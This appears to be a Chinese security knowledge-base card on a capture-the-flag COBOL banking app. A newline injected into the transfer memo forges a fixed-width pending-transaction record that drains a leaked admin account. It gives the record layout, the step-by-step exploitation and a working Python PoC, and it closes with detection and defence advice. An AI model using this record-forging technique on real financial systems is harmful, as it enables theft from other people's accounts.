---
id: web-generic-cobol-line-sequential-memo-newline-record-injection
title: COBOL 银行批处理换行注入：memo 注入伪造定长转账记录，从管理员巨额账户转出资金
type: scenario
domain: web
path: web/generic
technique: line-sequential-fixed-record-newline-injection
tags:
- cobol
- line-sequential
- newline-injection
- record-forgery
- business-logic
- banking
- batch-processing
- cgi
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1028
  verified_at: '2026-12-10T06:28:43+08:00'
  notes: 已对照原文与图 05-08 核对：PENDING 为 LINE SEQUENTIAL、transact 解析 send_account/receive_account/amount/memo 后经 102-Decode 与 105-DB-Transact 落盘，memo 注入 %0A 伪造定长记录（src 1-12/dst 14-25/credit 27-46/memo 48+），金额 PIC 9(18)V99 与 20 位定长、批处理 20 秒周期、admin 页 HTML 注释泄露巨额账号，均与原文及截图一致；原文作者自述机理未完全理解，卡内已标 confidence medium 并注明依据源码推断，未复现。
url: /docs/web/generic/web-generic-cobol-line-sequential-memo-newline-record-injection/
draft: false
kb_aliases:
- COBOL 换行注入
- memo 注入转账记录
- LINE SEQUENTIAL 伪造记录
- 定长记录注入
- 银行批处理注入
- 换行伪造交易
---

## 一句话结论

COBOL 银行应用的待处理交易文件 `pending.dat` 是 `ORGANIZATION IS LINE SEQUENTIAL`（一行一条记录），转账接口把表单 `memo` 经 URL 解码后直接拼进定长记录写盘；在 memo 中注入 `%0A` 即可让一条记录裂成两行，第二行按固定列布局（1-12 源账号、14-25 目的账号、27-46 金额 20 位、48+ 摘要 110 字节）被批处理线程当成一条新的转账记录，源账号填管理员的巨额余额账号、目的账号填攻击者账号，即可把管理员账户的钱转给攻击者购买 flag。

## 原理

- 该应用是 COBOL CGI（`?page=` 路由 login/register/home/manage/transact/flag/admin/batch），数据文件用 COBOL 文件系统：`PENDING` 声明 `ORGANIZATION IS LINE SEQUENTIAL`、`ACCESS IS SEQUENTIAL`——每条记录占一行，批处理 `103-DB-BatchProcess` 顺序读行、逐行解析并执行转账。
- 转账接口解析四个字段：`send_account`（账户下标）、`receive_account`（12 位账号）、`amount`、`memo`；`memo` 先做 `102-Decode`（URL 解码），再被放进记录末尾，由 `105-DB-Transact` 追加写 pending 文件。
- 由于字段是**定长**的（`05 Balance PIC 9(18)V99` 等，源/目的账号各 12 位、金额 20 位、memo 110 字节），批处理器对每行按列切片解析；攻击者在 memo 里写入换行后，文件多出一行，而这一行只要符合列布局就会被当成合法记录。
- 伪造记录的三段数据来源：管理员账号可从 `?page=admin` 页面泄露（HTML 注释里显示 12 位账号与 `$999999999999999999.99` 余额）；攻击者账号通过 `?page=manage` 新建后从 `?page=home` 读取；金额用 20 位定长数（如 `00000000000100000000`）填满 `PIC 9(18)V99`。
- 批处理器不校验"发起者是谁"，只按记录里的源账号扣款——伪造行的源账号是管理员账号，于是攻击者发起的正常转账之外，额外执行了一笔"管理员转给攻击者"的交易。
- **为什么成立**：行式队列把"记录边界"交给换行符，而用户可控字段未过滤 CR/LF；定长解析又让伪造行可以按已知列宽精确构造。两个设计叠加，等于允许外部输入向内部批处理队列注入任意交易记录。

## 触发条件

- COBOL/批处理系统以待处理文件（LINE SEQUENTIAL/CSV/行式队列）接收交易，逐行解析定长或分隔字段。
- 表单字段（如 memo/备注）未经 CR/LF 过滤即写入待处理文件。
- 记录布局（账号位数、金额位数、列位置）可从页面泄露或通过测试推断。
- 存在高余额账户（管理员）且批处理按记录源账号扣款，缺少发起者/权限校验。

## 利用步骤

1. 登录并注册自己的账户，记录自己的 12 位账号；访问 `?page=admin` 拿到管理员高余额账号（页面 HTML 注释泄露）。
2. 根据程序/PoC 确认记录布局：源账号 12 位、空格、目的账号 12 位、空格、金额 20 位、空格、memo；批处理按行读取。
3. 构造伪造记录行：`<管理员账号> <攻击者账号> <20位金额> A`。
4. 在正常转账请求的 `memo` 中前置 `A%0A` 再拼上述记录，使 pending 文件写入两行：原有交易行 + 伪造行。
5. 等待批处理周期（本案 20 秒）执行，查询余额确认到账；用余额购买 flag。

## PoC

```python
import requests

url = "https://modern-banking.example.com"
s = requests.Session()
s.post(f"{url}/?page=login", data={"action": "login", "username": "attacker", "password": "attacker"})

# 管理员高余额账号（?page=admin 的 HTML 注释泄露）
admin_account = [l for l in s.get(f"{url}/?page=admin").text.split("\n") if "<tr><td>" in l][0].split("<td>")[1].split("<")[0].strip()

# 新建并读取自己的 12 位账号
s.post(f"{url}/?page=manage", data={"action": "new"})
attacker_account = [l for l in s.get(f"{url}/?page=home").text.split("\n") if "<tr><td>" in l][0].split("<td>")[1].split("<")[0].strip()

# 按 COBOL 定长布局构造伪造记录：src 1-12 / dst 14-25 / credit 27-46 / memo 48+
record = f"{admin_account} {attacker_account} {'00000000000100000000'} A"

# memo 换行注入：先结束正常记录，再追加伪造记录行
data = f"action=send&send_account=1&receive_account={attacker_account}&amount=1&memo=A%0A{record}"
s.post(f"{url}/?page=transact", data=data.encode(),
       headers={"Content-Type": "application/x-www-form-urlencoded"})
# 等待批处理（每 20 秒）后刷新余额并购买 flag
```

## 变体与关联

- 队列格式变体：CSV/TSV 导出、syslog、邮件 spool、消息队列文本协议同样"一行一条消息"，在任意可控字段注入换行即可伪造记录。
- 布局探测：固定列位置可由程序（开源 COBOL 代码/反编译）或按页面显示格式推断；分隔符格式则用多余分隔符注入字段。
- 关联：其他业务逻辑金额/订单篡改（`web-generic-payment-amount-tamper-no-order-binding` 等）只改请求值；本卡是"向内部批处理队列注入整条记录"，效果是伪造他人账户发起交易。
- 局限：原文作者未完全解释机理，卡内机理依据其泄露的 COBOL 源码（LINE SEQUENTIAL、102-Decode、定长布局）与成功截图推断，confidence 记 medium。

## 检测与防御

- 检测：memo/备注字段出现 `%0A`/`%0D`/裸换行；pending/队列文件出现与请求数量不符的多余记录；同一用户余额异常增长；批处理日志出现源账号非发起者的交易。
- 防御：所有文本字段入库/入队前过滤 CR/LF 并按字段长度截断；不要用行式文件承载交易，改用数据库事务 + 长度前缀/二进制记录；批处理校验发起者与源账号的归属、二次余额校验与限额；高余额账户交易双人复核。
